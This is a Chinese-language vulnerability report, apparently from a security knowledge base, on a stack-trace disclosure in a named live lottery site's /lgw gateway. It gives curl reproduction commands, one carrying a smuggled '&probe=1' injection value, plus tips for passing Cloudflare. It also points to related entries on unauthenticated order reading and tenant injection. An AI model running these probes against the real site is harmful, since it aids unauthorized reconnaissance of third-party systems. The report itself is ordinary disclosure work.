# www.88tvb.win /lgw/games/query_draw_times_data/{gameCode} 500 完整 Java 堆栈泄露

## 0. 目标与指纹

| 项 | 值 |
|---|---|
| 站点 | https://www.88tvb.win（Cloudflare 前置，HTTP/2） |
| 网关 | TCG LGS 网关 `/lgw`（Jersey 1.x + WebLogic + EJB 远程调用） |
| 入口 | `GET /lgw/games/query_draw_times_data/{gameCode}` |
| 现象 | 不存在的 gameCode → HTTP 500 + 8652B，body 直接回吐完整 Java 调用栈 |
| 租户头 | `Merchant: <merchantCode>`（前端 bundle 硬编码，公开可得，不是凭据） |

## 1. 前置条件

- 零账号、零会话、零 Authorization、零 Cookie
- `Merchant` 头填该实例已注册的租户码（或任意值，实测均走到同一 EJB 层）
- 执行机 `curl -4 -sk --noproxy '*' --path-as-is`，单线程间隔 ≥1.5s

## 2. 复现命令

```bash
H=https://www.88tvb.win
C=(-4 -sk --noproxy '*' --path-as-is \
   -H 'Merchant: 88tvbhkdf1' -H 'Device: web' -H 'Language: CN')

# 0) 基线：合法 gameCode
curl "${C[@]}" "$H/lgw/games/query_draw_times_data/TC11X5" \
     -w '\n[%{http_code} %{size_download}]\n'

# 1) 主判据：不存在的 gameCode
curl "${C[@]}" "$H/lgw/games/query_draw_times_data/TC11X5zzzzzzzzzz" \
     -o r1.body -w '[%{http_code} %{size_download}]\n'

# 2) 注入形态对照（长度相同、带 %26probe%3D1 + 尾空格）
curl "${C[@]}" "$H/lgw/games/query_draw_times_data/TC11X5%26probe%3D1%20" \
     -o r2.body -w '[%{http_code} %{size_download}]\n'
md5sum r1.body r2.body
grep -cE 'http://|TCG-LOTTERY|lds-service|lgs-service|&probe|probe=' r2.body
```

## 3. 判据

### 3.1 基线（证明端点无需认证即可访问）

```http
GET /lgw/games/query_draw_times_data/TC11X5 HTTP/1.1
Host: www.88tvb.win
Merchant: 88tvbhkdf1
Device: web
Language: CN
```

```http
HTTP/2 200 / 225B

[{"priority":1,"drawInterval":"00:00:00~04:58:00","drawTimes":150,"frequencySeconds":120,"initialDrawTime":null},
 {"priority":2,"drawInterval":"06:00:00~23:58:00","drawTimes":540,"frequencySeconds":120,"initialDrawTime":null}]
```

### 3.2 主判据（堆栈泄露）

```http
GET /lgw/games/query_draw_times_data/TC11X5zzzzzzzzzz HTTP/1.1
Host: www.88tvb.win
Merchant: 88tvbhkdf1
Device: web
Language: CN
```

```http
HTTP/2 500 / 8652B

{"success":false,"errorCode":"LGS_UNKNOWN_ERROR",
 "message":"This gameCode is not exsist in LGS_GAME
   at com.tcg.lgs.oldservice.LgsGameServiceBean.getDrawTimesDataByGameCode(LgsGameServiceBean.java:48)
   at com.tcg.lgs.oldservice.ejb_LgsGameService_5tpayg_LgsGameServiceRemoteImpl_WLSkel.invoke(...)
   at weblogic.rmi.internal.ServerRequest.sendReceive(ServerRequest.java:226)
   at weblogic.rmi.cluster.ClusterableRemoteRef.invoke(ClusterableRemoteRef.java:474)
   at com.tcg.gateway.controller.GameResou…Controller.getGameDrawTimesData(...Controller.java:725)
   at com.sun.jersey.server.impl.application.WebApplicationImpl._handleRequest(WebApplicationImpl.java:1460) …"}
```

> 注：原始材料中该类名被自动化脱敏规则替换成 `GameResoucommand execution validation.java`（`rce` → `command execution validation`），按上下文应为 `com.tcg.gateway.controller.GameResourceController.java:725`。此处如实标注为推断，不改写原始回显。

判据三件套：

1. HTTP 500（不是 4xx 参数校验，也不是统一包装的 `{"success":false,"message":"..."}` 单句）
2. body 同时出现「业务包名 + 源码行号」与「容器/框架栈帧」：`com.tcg.*`、`weblogic.rmi.*`、`com.sun.jersey.*`
3. 正文长度稳定（本实例 8652B，重复请求逐字节一致）

## 4. 关键对照：为什么这不是注入 / SSRF

同长度注入形态（`TC11X5%26probe%3D1%20`）与等长纯不存在形态（`TC11X5zzzzzzzzzz`）：

- 状态码相同（500）
- 字节数相同（8652B）
- md5 完全相同（`3c5b3525e41e856a0090a7f8069f1036`）
- 正文不含 `http://`，不含 `TCG-LOTTERY` / `lds-service` / `lgs-service`，不含 `&probe` / `probe=`

结论：`gameCode` 路径段没有内部 URL 拼接，本条泄露只因「主键不存在」，与 Merchant 拼接型注入（见 kb#1280 `/lgw/draw/download/numero/{gameId}`）机理无关。**不要把这发当注入结果上报。**

## 5. 泄露内容清单

- 内部 EJB 实现类 + 精确行号：`com.tcg.lgs.oldservice.LgsGameServiceBean.getDrawTimesDataByGameCode(LgsGameServiceBean.java:48)`
- EJB 远程代理：`ejb_LgsGameService_5tpayg_LgsGameServiceRemoteImpl_WLSkel.invoke(Unknown Source)`（`5tpayg` 为部署单元/应用名）
- WebLogic RMI 集群引用：`weblogic.rmi.internal.ServerRequest.sendReceive(ServerRequest.java:226)`、`weblogic.rmi.cluster.ClusterableRemoteRef.invoke(ClusterableRemoteRef.java:474)`
- 网关 Controller + 行号：`…GameResou…Controller.getGameDrawTimesData(...Controller.java:725)`
- 框架指纹：Jersey 1.x、WebLogic、Shiro、Pitchfork、Weld（随栈帧一并出现）
- 业务错误串：`LGS_UNKNOWN_ERROR` / `This gameCode is not exsist in LGS_GAME`（原文拼写错误 `exsist`，可作指纹）

## 6. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 200 且正常业务 JSON | 传了合法 gameCode，不会触发异常；必须传不存在的值 |
| 500 但 message 只有一句、无栈 | 全局异常处理器已收口，本条不成立 |
| `curl: (35)` / 空响应 | 走了 mitm 代理 → `--noproxy '*'` |
| `%26` 被客户端解码导致对照失败 | 加 `--path-as-is` |
| 404 / 405 | 该实例未注册此路由或方法不对（必须 GET） |
| 403 / `Just a moment` | Cloudflare 边缘拦截，换出口或补浏览器 UA；本实例实测正常通过 CF |
| 响应被 gzip 改写、md5 对不上 | 代理或中间层压缩；直连并在 curl 加 `--compressed` 前后各试一次 |

## 7. 与既有条目的关系

- kb#1280：`/lgw/draw/download/numero/{gameId}` 的 **Merchant 参数注入**（内部 URL 回显）——不同入口、不同根因
- kb#1055：`/lgw/v2/orders/.../merchant/winning/recent` **零凭据越权读单**——不同入口
- kb#733：`/wps/system/settings/consolidated` **跨租户配置泄露**——不同网关
- 本条的独立价值：把该端点的影响面从「需已认证会员」扩大到**匿名可达**，且泄露层级是内部 EJB 调用链与行号，比上游基址更利于源码级定位